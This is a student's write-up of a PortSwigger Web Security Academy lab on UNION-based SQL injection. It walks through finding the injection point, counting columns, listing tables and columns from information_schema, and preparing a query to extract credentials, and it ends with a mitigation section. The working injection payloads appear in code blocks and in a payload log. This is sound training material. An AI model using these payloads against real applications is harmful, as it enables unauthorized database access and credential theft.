# Lab 01: SQL Injection – Listing Database Contents on Non-Oracle Databases

> [!info] Lab details
> - **Platform:** PortSwigger Web Security Academy
> - **Difficulty:** Practitioner
> - **Category:** SQL injection
> - **Technique:** UNION-based SQL injection and database enumeration
> - **Date documented:** 2026-12-16
> - **Status:** In progress — credential extraction and administrator login still need confirmation

[Open the official lab](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle)

## Objective

The product category filter is vulnerable to SQL injection. The application returns query results in its response, allowing a UNION attack to enumerate database metadata, identify the table and columns containing user credentials, retrieve the records, and log in as `administrator`.

## Environment

- Kali Linux
- Burp Suite Community Edition
- Burp Proxy and Repeater
- PortSwigger Web Security Academy lab instance

## Methodology and findings

### 1. Identify the injection point

Browse to a product category and inspect the request in **Proxy → HTTP history**. Send the category filter request to Repeater.

Example request path:

`/filter?category=Gifts`

**Finding:** The `category` parameter is the injection point used during this lab.

### 2. Determine the number of columns

Payload tested:

```sql
'+UNION+SELECT+'abc','def'--
```

**Why:** A UNION query must return the same number of columns as the original query, and the corresponding columns must have compatible data types. The response displaying both marker values, `abc` and `def`, confirmed that a two-column text result worked.

**Result:** Two compatible text columns were identified.

### 3. Enumerate database tables

Payload tested:

```sql
'+UNION+SELECT+table_name,NULL+FROM+information_schema.tables--
```

**Why:**
- `information_schema.tables` exposes metadata about tables in supported database systems.
- `table_name` selects each table's name.
- `NULL` supplies the second UNION column.

**Discovered table:**

`users_fgybbq`

### 4. Enumerate columns in the users table

Payload tested:

```sql
'+UNION+SELECT+column_name,NULL+FROM+information_schema.columns+WHERE+table_name='users_fgybbq'--
```

**Why:**
- `information_schema.columns` exposes column metadata.
- `column_name` selects the column names.
- The `WHERE` clause limits results to the discovered users table.

**Discovered columns:**

| Column | Purpose |
|---|---|
| `username_frjweq` | Stores usernames |
| `password_mzepbr` | Stores passwords |

### 5. Retrieve user records

Payload prepared:

```sql
'+UNION+SELECT+username_frjweq,password_mzepbr+FROM+users_fgybbq--
```

**Purpose:** Select the username and matching password values from the discovered users table.

**Status:** The payload was prepared, but the actual response and administrator password have not been recorded in this note. Do not add real credentials to this public repository.

### 6. Administrator login

**Pending:** Use the administrator credential obtained in the lab and verify the PortSwigger **Lab Solved** message. Update this section only after confirming success.

## Consolidated discoveries

| Item | Value |
|---|---|
| Injection point | `category` parameter |
| UNION result columns | 2 |
| Users table | `users_fgybbq` |
| Username column | `username_frjweq` |
| Password column | `password_mzepbr` |

## Payload log

| Stage | Payload | Outcome |
|---|---|---|
| Column-count / text compatibility | `'+UNION+SELECT+'abc','def'--` | Successful; both markers appeared |
| Table enumeration | `'+UNION+SELECT+table_name,NULL+FROM+information_schema.tables--` | Successful; users table identified |
| Column enumeration | `'+UNION+SELECT+column_name,NULL+FROM+information_schema.columns+WHERE+table_name='users_fgybbq'--` | Successful; username and password columns identified |
| Record retrieval | `'+UNION+SELECT+username_frjweq,password_mzepbr+FROM+users_fgybbq--` | Prepared; response not yet documented |

No failed payloads were recorded during this session. Add failed attempts only with the actual response/error and what was learned.

## Key concepts learned

- **SQL injection:** Improperly handled input can change the meaning of a database query.
- **UNION:** Combines result sets from separate SELECT queries; compatible column counts and types are required.
- **Database enumeration:** Discovering database structure, including tables and columns.
- **`information_schema`:** A metadata catalogue available in many database systems, including MySQL.
- **Data extraction:** Selecting data from a discovered table once its schema is known.

## Mitigation

- Use parameterized queries / prepared statements rather than concatenating untrusted input into SQL.
- Apply allowlist validation where appropriate.
- Give the application database account only the privileges it needs.
- Avoid returning SQL errors or sensitive query results to users.
- Log and monitor suspicious input and database errors.

## Completion checklist

- [x] Identify the category injection point
- [x] Confirm two compatible text columns
- [x] Enumerate the users table
- [x] Enumerate username and password columns
- [ ] Run the credential extraction query and inspect its response
- [ ] Log in as `administrator`
- [ ] Confirm the lab is solved

## Personal takeaway

I first tested the UNION column count, then used the database metadata catalogue to discover the users table and its column names. This showed me why database enumeration is usually a sequence: identify the query shape, find the table, find its columns, and only then retrieve the relevant records.
